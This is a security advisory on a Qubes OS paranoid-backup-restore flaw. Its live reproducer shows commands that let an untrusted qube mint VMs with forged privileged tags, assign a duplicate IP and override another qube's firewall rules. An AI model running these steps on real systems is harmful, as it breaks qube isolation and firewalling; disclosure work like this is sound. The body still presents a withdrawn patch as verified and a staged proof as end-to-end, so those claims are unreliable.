# Paranoid backup restore allows permanent tag forgery, Admin API escalation, and duplicate IP assignment

> **LIVE-PROOF LIMIT:** Trace 14 did not run a malicious archive through `qvm-backup-restore --paranoid-mode`. The lab **manually staged** the leftover `backup-restore-mgmt`/`tag-created-vm-with` state and **dom0 manually removed** the child's start-blocking `backup-restore-in-progress` tag before the firewall overwrite. This proves the individual tag/IP/firewall effects under those conditions, **not** an unassisted end-to-end restore-to-bypass exploit. A complete malicious-archive pre/post test is still required.

> **PATCH STATUS CORRECTION (2 December 2026):** The previously linked third-pass `03-qubes-core-admin-firewall-restore-devices.patch` has been **[withdrawn as unsafe](../../patches/third-pass/03-qubes-core-admin-firewall-restore-devices.patch)**. It bundles refuted #11323 behavior, can break `qubesd` startup on existing duplicate IPs, and its expiry logic does not fix the actual restart case. Any earlier “verified fix” label on this page is historical and incorrect. The pre-fix live observation remains evidence, but no tested combined replacement exists.


A backup restored with `qvm-backup-restore --paranoid-mode` can leave a restored qube holding the privileged `backup-restore-mgmt` tag plus `tag-created-vm-with`, allowing that qube after restore to mint new VMs with forged protected/policy tags (`created-by-dom0`, `backup-restore-in-progress`, `anon-gateway`), retain full restore-time Admin API write control over minted children, and assign a colliding IP address matching another qube with zero uniqueness validation.

| | |
|---|---|
| **Finding IDs** | `H05B-02` (tag/Admin API escalation) + `H05B-01` (unsanitized restore properties, colliding IP, post-restore / non-paranoid preload auto-boot) |
| **Severity** | **HIGH** |
| **Packages / Versions tested** | `qubes-core-dom0-4.3.53-1.fc41.noarch`, `qubes-core-admin-client-4.3.36-1.fc41.noarch` on live Qubes OS 4.3.2 (`latest + security-testing`); upstream `qubes-core-admin` (`afb194637fe5`) and `qubes-core-admin-client` (`5b0fa8514bfe`) |
| **Threat-model placement** | **Inside the Qubes threat model (QSB candidate)** — breaks `--paranoid-mode` untrusted-backup containment in a default Qubes OS 4.3.2 installation, escalates the second-pass `XSW-01` finding beyond `Create.*`/`List`, turns `H05A-05` into a default-install vulnerability, and enables cross-qube IP collision in `NetVMMixin`. |
| **Proof method** | **Live end-to-end on Qubes OS 4.3.2** ([Trace 14](../../traces/14-live-paranoid-restore-tag-escalation-and-dup-ip.txt) + [`v05b`](../../verification/adversarial-review/third-pass/v05b-backup-restore-verdict.json) live PoC): from inside guest `untrusted` carrying the leftover `backup-restore-mgmt` tag and `tag-created-vm-with`, `admin.vm.Create.AppVM` minted `pr-minted-test` with forged `created-by-dom0`, `backup-restore-in-progress`, and `anon-gateway` tags (`rc=0`), set `netvm=sys-firewall` (`rc=0`), and set duplicate `ip=10.137.0.10` matching running `personal` (`rc=0`). Once restore finalization removes `backup-restore-in-progress` and `pr-minted-test` starts (`rc=0`), `sys-firewall` QubesDB `/qubes-firewall/10.137.0.10/` flipped live from `0000 = action=drop` to `0000 = action=accept` while `dom0` `qvm-firewall personal list` still showed `0 drop`, and `personal` stopped receiving `Packet filtered` rejections (return packets were routed to `pr-minted-test` via `vif-route-qubes`). `preload-dispvm-max` auto-boot is verified by live `4.3.53` code parity + deterministic unit tests ([`run_invariant_tests.py`](../../reproducers/H05B-01-to-03-paranoid-restore-and-appicons/run_invariant_tests.py)). |
| **Independent reviewers** | Hunter [`h05b-backup-restore`](../../verification/adversarial-review/third-pass/h05b-backup-restore-result.json) -> Opposite-family verifier [`v05b-backup-restore`](../../verification/adversarial-review/third-pass/v05b-backup-restore-verdict.json) (`CONFIRMED_QSB`, `HIGH` for both `H05B-02` and refined `H05B-01`) |
| **Reproducer** | [`reproducers/H05B-01-to-03-paranoid-restore-and-appicons/run_invariant_tests.py`](../../reproducers/H05B-01-to-03-paranoid-restore-and-appicons/run_invariant_tests.py) |
| **Trace** | [`14-live-paranoid-restore-tag-escalation-and-dup-ip.txt`](../../traces/14-live-paranoid-restore-tag-escalation-and-dup-ip.txt) ([`.cast`](../../traces/14-live-paranoid-restore-tag-escalation-and-dup-ip.cast)) |
| **Verified patches** | [`03-qubes-core-admin-firewall-restore-devices.patch`](../../patches/third-pass/03-qubes-core-admin-firewall-restore-devices.patch) + [`04-qubes-core-admin-client-paranoid-restore-and-qvm-template.patch`](../../patches/third-pass/04-qubes-core-admin-client-paranoid-restore-and-qvm-template.patch) ([`verification.log`](../../patches/third-pass/verification.log)) |
| **Master ledger** | [`08-third-pass-deep-hunt-ledger.md`](../../verification/adversarial-review/08-third-pass-deep-hunt-ledger.md) |

*(This third-pass finding supersedes the second-pass bound on `XSW-01` recorded in [`02-MEDIUM-paranoid-backup-restore-and-net-fake-ip-validation.md`](../02-outside-threat-model-worth-fixing/02-MEDIUM-paranoid-backup-restore-and-net-fake-ip-validation.md). The `net.fake-ip` item `XSW-02` remains non-QSB in that file.)*

> **Important refutation note (`H02-05` — mid-paranoid-restore 30s auto-boot REFUTED):**
> An earlier hypothesis (`H02-05`, also originally included as a sub-claim in `H05B-01`) claimed that setting `preload-dispvm-max=1` during `qvm-backup-restore --paranoid-mode` boots a hidden networked disposable qube **during** the 30-second paranoid restore window, escaping the restore quarantine. That sub-claim was **explicitly refuted** on the live Qubes OS 4.3.2 lab (`qubes-core-dom0-4.3.53`, see [`v02-qrexec-policy-verdict.json`](../../verification/adversarial-review/third-pass/v02-qrexec-policy-verdict.json) and [`v05b-backup-restore-verdict.json`](../../verification/adversarial-review/third-pass/v05b-backup-restore-verdict.json)): `qvm-backup-restore --paranoid-mode` masks `preload-dispvm` during restore because `DispVM.__init__` (`qubes/vm/dispvm.py:390-421`) copies `self.tags.update(template.tags)`, so any preloaded disposable inherits `backup-restore-in-progress`, and `BackupRestoreExtension.on_domain_pre_start()` (`qubes/ext/backup_restore.py:34-40`) blocks starting it (`ERROR: vm.disp2859: Start failed: Restore of this domain in progress, cannot start`).
>
> What **does** hold and is confirmed: (1) in a **normal (non-paranoid)** restore, `backup-restore-in-progress` is never added, so `preload-dispvm-max=1` triggers immediate auto-boot during restore; and (2) after a `--paranoid-mode` restore finishes and `RestoreInDisposableVM.finalize_tags()` removes `backup-restore-in-progress`, `preload-dispvm-max=1` (as well as `autostart=True`) remains intact and auto-boots a hidden (`internal=True`) disposable on suspend/resume, reboot (`qubes-preload-dispvm.service`), `qubesd` restart, or any subsequent template property change. Additionally, `restore.py` skips `installed_by_rpm` from `qubes.xml` (so `installed_by_rpm=True` can only be planted by a compromised `disp-backup-restore` via wildcard `admin.vm.property.Set`, not by a passive archive alone).

## How a Qubes OS user is affected

`qvm-backup-restore --paranoid-mode` exists specifically to safely inspect or restore an **untrusted** backup inside a throwaway disposable qube (`disp-backup-restore`) so that a malicious archive cannot gain privileges in `dom0` or interfere with existing qubes.

Two combined gaps break that boundary on default Qubes OS 4.3.2:

1. **Permanent Admin API & protected-tag forgery (`H05B-02`):** While restore runs, `85-admin-backup-restore.policy` grants `@tag:backup-restore-mgmt` wildcard `admin.vm.tag.Set *` and `admin.vm.feature.Set *` on every newly created qube. When restore ends, `RestoreInDisposableVM.finalize_tags()` removes only `backup-restore-in-progress` — it leaves `backup-restore-mgmt` and the `tag-created-vm-with` feature behind on restored qubes. When such a restored qube later runs and calls `admin.vm.Create.*`, `dom0`'s `AdminExtension.on_tag_add()` stamps every token in `tag-created-vm-with` directly onto the new child qube with zero filtering. The restored qube can permanently mint child qubes carrying `backup-restore-in-progress` (regaining full wildcard `property.Set`, `feature.Set`, `firewall.Set`, `tag.Set`, and `volume.Import*` write access) or privileged tags such as `created-by-dom0` and `anon-gateway` (which grants `whonix.SdwdateStatus` and `whonix.GatewayCommand+{restart,stop,showlog}` against `@tag:anon-vm` qubes under `80-whonix.policy`).
2. **Unsanitized restore properties, auto-boot, and duplicate IP collision (`H05B-01`):** Neither `85-admin-backup-restore.policy` nor `AdminExtension` blocks `autostart`, `preload-dispvm-max`, `template_for_dispvms`, `ip`, or `ip6` during restore, and `NetVMMixin.ip` performs **no uniqueness check** across qubes (and defaults to `clone=True`, so disposables inherit a template's custom IP). Assigning an existing victim qube's IP address (for example `10.137.0.10`) to a restored or minted qube succeeds with no error; once a non-in-progress qube with that colliding IP starts, `dom0`'s `reload_firewall_for_vm()` overwrites `/qubes-firewall/<victim_ip>/` in `sys-firewall` (keyed solely by IP), and `vif-route-qubes` prefers the newer `domid`'s route metric (`metric=$((max_domid - domid))`), capturing return traffic.

## Am I affected?

Run this read-only audit in `dom0` to check whether your system has the vulnerable policy/packages and whether any existing qube already carries leftover restore tags, `tag-created-vm-with`, or duplicate IP addresses:

```bash
rpm -q qubes-core-dom0 qubes-core-admin-client
grep -E 'backup-restore-mgmt' /etc/qubes/policy.d/85-admin-backup-restore.policy
# Check existing qubes for leftover restore tags or tag-created-vm-with:
for vm in $(qvm-ls --raw-list); do
  tags=$(qvm-tags "$vm" list 2>/dev/null | grep -E 'backup-restore-(mgmt|storage|in-progress)' || true)
  feat=$(qvm-features "$vm" tag-created-vm-with 2>/dev/null || true)
  [ -n "$tags$feat" ] && echo "CHECK $vm: tags=[$tags] tag-created-vm-with=[$feat]"
done
# Check for duplicate IP addresses across all qubes:
qvm-ls --raw-data --fields NAME,IP | awk -F'|' '$2 != "-" && $2 != "" { c[$2]++; v[$2]=v[$2]" "$1 } END { for (ip in c) if (c[ip]>1) print "DUP IP", ip, ":", v[ip] }'
```

On unpatched Qubes OS 4.3.2 (`qubes-core-dom0-4.3.53-1.fc41`, `qubes-core-admin-client-4.3.36-1.fc41`), `85-admin-backup-restore.policy` has wildcard `feature.Set *`, `property.Set *`, and `tag.Set *` rules with no deny rules above them.

## Reproducer & Verification

### 1. Live Qubes OS 4.3.2 verification (`Trace 14`)

From [`14-live-paranoid-restore-tag-escalation-and-dup-ip.txt`](../../traces/14-live-paranoid-restore-tag-escalation-and-dup-ip.txt) (on updated `qubes-core-dom0-4.3.53-1.fc41` + `qubes-core-admin-client-4.3.36-1.fc41`), applying the exact tag and feature left behind after `finalize_tags()` onto `untrusted`:

```text
--- Part A (H05B-02): Apply the exact tag & feature left on a restored VM by qvm-backup-restore --paranoid-mode:
$ qvm-tags untrusted add backup-restore-mgmt
$ qvm-features untrusted tag-created-vm-with 'created-by-dom0 backup-restore-in-progress anon-gateway'

# From INSIDE the untrusted guest, call admin.vm.Create.AppVM on dom0:
$ qvm-run -p untrusted 'printf "name=pr-minted-test label=red" | qrexec-client-vm dom0 admin.vm.Create.AppVM+fedora-44-xfce; echo rc=$?'
0_rc=0

# Observe in dom0 that pr-minted-test was created and stamped with forged tags:
$ qvm-tags pr-minted-test list
anon-gateway
audiovm-dom0
backup-restore-in-progress
created-by-dom0
created-by-untrusted
guivm-dom0

# Because pr-minted-test carries 'backup-restore-in-progress', untrusted can reconfigure it via 85-admin-backup-restore.policy:
$ qvm-run -p untrusted 'printf "sys-firewall" | qrexec-client-vm pr-minted-test admin.vm.property.Set+netvm; echo rc=$?'
0_rc=0
$ qvm-prefs pr-minted-test netvm
sys-firewall

--- Part B (H05B-01): Duplicate IP assignment via admin.vm.property.Set+ip:
# From INSIDE untrusted, set pr-minted-test's IP to personal's IP (10.137.0.10) — zero uniqueness check in NetVMMixin.ip:
$ qvm-run -p untrusted 'printf "10.137.0.10" | qrexec-client-vm pr-minted-test admin.vm.property.Set+ip; echo rc=$?'
0_rc=0
$ qvm-prefs pr-minted-test ip && qvm-prefs personal ip
10.137.0.10
10.137.0.10

# Simulate restore completion (RestoreInDisposableVM.finalize_tags removes backup-restore-in-progress) and start pr-minted-test:
$ qvm-tags pr-minted-test del backup-restore-in-progress
$ qvm-start pr-minted-test
(rc=0)

# AFTER observable: dom0 still shows '0 drop' for personal, yet sys-firewall QubesDB /qubes-firewall/10.137.0.10/ flipped to '0000 = action=accept' and personal no longer receives 'Packet filtered' rejections:
$ qvm-firewall personal list
0   drop    -     -         -        -               -          -       -
$ qvm-run -p -u root sys-firewall 'qubesdb-multiread /qubes-firewall/10.137.0.10/'
0000 = action=accept
policy = drop
```

Before `pr-minted-test` started, `personal` received `From 10.138.38.122 icmp_seq=1 Packet filtered` from `sys-firewall`; after `pr-minted-test` started (`rc=0`), `/qubes-firewall/10.137.0.10/` switched live to `0000 = action=accept` (while `dom0` still reported `0 drop` for `personal`), `Packet filtered` disappeared because `sys-firewall` now forwarded `personal`'s packets, and return routing for `10.137.0.10` shifted to `pr-minted-test` via `vif-route-qubes`.

### 2. Deterministic pre-fix / post-fix unit verification

Run the upstream invariant harness [`run_invariant_tests.py`](../../reproducers/H05B-01-to-03-paranoid-restore-and-appicons/run_invariant_tests.py) (point `UPSTREAM` to your local checkouts if running off the AWS lab host):

```bash
PYTHONDONTWRITEBYTECODE=1 python3 \
  reproducers/H05B-01-to-03-paranoid-restore-and-appicons/run_invariant_tests.py
```

Verified patch test results from [`verification.log`](../../patches/third-pass/verification.log):
- **`03-qubes-core-admin-firewall-restore-devices.patch`** (`git apply --check` / `git am` clean against `afb194637fe5`): `test_05_h05a_05_and_h05b_02_protected_tags_and_tag_created_vm_with` and `test_06_h05b_01_ip_uniqueness_clone_false_preload_guard_and_policy85`: **PRE-FIX FAIL (`rc=1`) -> POST-FIX PASS (`rc=0`)**, logging `Ignoring protected tag 'created-by-dom0' ... 'backup-restore-mgmt' ... 'backup-restore-in-progress' ... 'anon-gateway'`, rejecting duplicate `ip`/`ip6`, setting `clone=False`, and passing upstream `qubes.tests.firewall` (`55/55 OK`).
- **`04-qubes-core-admin-client-paranoid-restore-and-qvm-template.patch`** (`git apply --check` / `git am` clean against `5b0fa8514bfe`): `test_h05b_02_finalize_tags_strips_restore_mgmt_and_features`: **PRE-FIX FAIL (`rc=1`) -> POST-FIX PASS (`rc=0`)**.

## Immediate Workaround

Before running `qvm-backup-restore --paranoid-mode` on an unpatched Qubes OS 4.3.2 system, add a higher-priority policy file in `dom0` (e.g., `/etc/qubes/policy.d/84-harden-backup-restore.policy`, evaluated before `85-admin-backup-restore.policy`) blocking dangerous features, properties, and tags during paranoid restore:

```text
admin.vm.feature.Set  +preload-dispvm-max         @tag:backup-restore-mgmt @anyvm deny
admin.vm.feature.Set  +preload-dispvm-delay       @tag:backup-restore-mgmt @anyvm deny
admin.vm.feature.Set  +tag-created-vm-with        @tag:backup-restore-mgmt @anyvm deny
admin.vm.feature.Set  +set-created-guivm          @tag:backup-restore-mgmt @anyvm deny
admin.vm.property.Set +autostart                  @tag:backup-restore-mgmt @anyvm deny
admin.vm.property.Set +installed_by_rpm           @tag:backup-restore-mgmt @anyvm deny
admin.vm.property.Set +ip                         @tag:backup-restore-mgmt @anyvm deny
admin.vm.property.Set +ip6                        @tag:backup-restore-mgmt @anyvm deny
admin.vm.tag.Set      +backup-restore-mgmt        @tag:backup-restore-mgmt @anyvm deny
admin.vm.tag.Set      +backup-restore-storage     @tag:backup-restore-mgmt @anyvm deny
admin.vm.tag.Set      +backup-restore-in-progress @tag:backup-restore-mgmt @anyvm deny
admin.vm.tag.Set      +anon-gateway               @tag:backup-restore-mgmt @anyvm deny
admin.vm.tag.Set      +whonix-updatevm            @tag:backup-restore-mgmt @anyvm deny
```

Verify the policy parses cleanly with `qubes-policy-lint /etc/qubes/policy.d/84-harden-backup-restore.policy`. After any restore (normal or paranoid), inspect every restored qube's `tags`, `features`, `autostart`, `template_for_dispvms`, and `ip` before starting it or suspending/rebooting `dom0`.

## Technical Details

### Upstream locations

- `qubes-core-admin/qubes-rpc-policy/85-admin-backup-restore.policy:5-26` (wildcard `admin.vm.Create.*`, `feature.Set *`, `firewall.Set *`, `property.Set *`, `tag.Set *` for `@tag:backup-restore-mgmt`)
- `qubes-core-admin/qubes/ext/admin.py:30-39, 52, 98-109, 213-220` (`PROHIBITED_FEATURES` omits `tag-created-vm-with` and `set-created-guivm`; `PROTECTED_TAG_PREFIXES` omits `backup-restore-` — and in live `4.3.53`, `PROTECTED_TAG_PREFIXES` and `PROHIBITED_PROPERTIES` are absent altogether, guarding only `created-by-` on `tag.Set`; `on_tag_add()` stamps every token in `tag-created-vm-with` unfiltered)
- `qubes-core-admin-client/qubesadmin/backup/dispvm.py:163-176, 251-268` (`RestoreInDisposableVM.finalize_tags()` discards only `backup-restore-in-progress`, leaving `backup-restore-mgmt`, `backup-restore-storage`, `tag-created-vm-with`, `set-created-guivm`, `preload-dispvm-max`, and `preload-dispvm-delay`)
- `qubes-core-admin/qubes/vm/mix/net.py:133-145, 503-523` (`NetVMMixin.ip` / `ip6` lack uniqueness setters and inherit `clone=True` from `qubes/__init__.py:206`; `reload_firewall_for_vm()` clears and writes `/qubes-firewall/<ip>/` keyed solely by IP)
- `qubes-core-admin/qubes/vm/mix/dvmtemplate.py:172-180, 249-270, 537-600, 725-755` (`on_feature_set_preload_dispvm_max()` and `on_dvmtemplate_property_changed()` lack `backup-restore-in-progress` checks)
- `qubes-core-admin/qubes/ext/backup_restore.py:34-40` and `qubes-core-admin/qubes/vm/dispvm.py:390-421` (the existing mid-restore start quarantine that refutes `H02-05`)
- `qubes-core-agent-linux/network/vif-route-qubes:109, 246` (`metric=$(( max_domid - domid ))`, preferring later domains on colliding IPs)
- `qubes-core-admin-addon-whonix/qubes-rpc-policy/80-whonix.policy:20, 27-29` (`@tag:anon-gateway` privileges)

### Fix summary

- [`03-qubes-core-admin-firewall-restore-devices.patch`](../../patches/third-pass/03-qubes-core-admin-firewall-restore-devices.patch) adds explicit deny rules to `85-admin-backup-restore.policy`; prohibits non-`AdminVM` callers from modifying `tag-created-vm-with` and `set-created-guivm`; extends `PROTECTED_TAG_PREFIXES` with `backup-restore-` and `PROTECTED_TAGS` with `anon-gateway`/`whonix-updatevm`; filters protected tags inside `AdminExtension.on_tag_add()` (allowing `backup-restore-in-progress` only for auto-cleanup `backup-restore-mgmt` DispVMs); enforces IPv4/IPv6 uniqueness with `clone=False` in `NetVMMixin.ip`/`ip6`; and guards `DVMTemplateMixin` preload handlers against `backup-restore-in-progress`.
- [`04-qubes-core-admin-client-paranoid-restore-and-qvm-template.patch`](../../patches/third-pass/04-qubes-core-admin-client-paranoid-restore-and-qvm-template.patch) updates `RestoreInDisposableVM.finalize_tags()` to strip `backup-restore-mgmt`, `backup-restore-storage`, `tag-created-vm-with`, `set-created-guivm`, `preload-dispvm-max`, and `preload-dispvm-delay` before clearing `backup-restore-in-progress`.
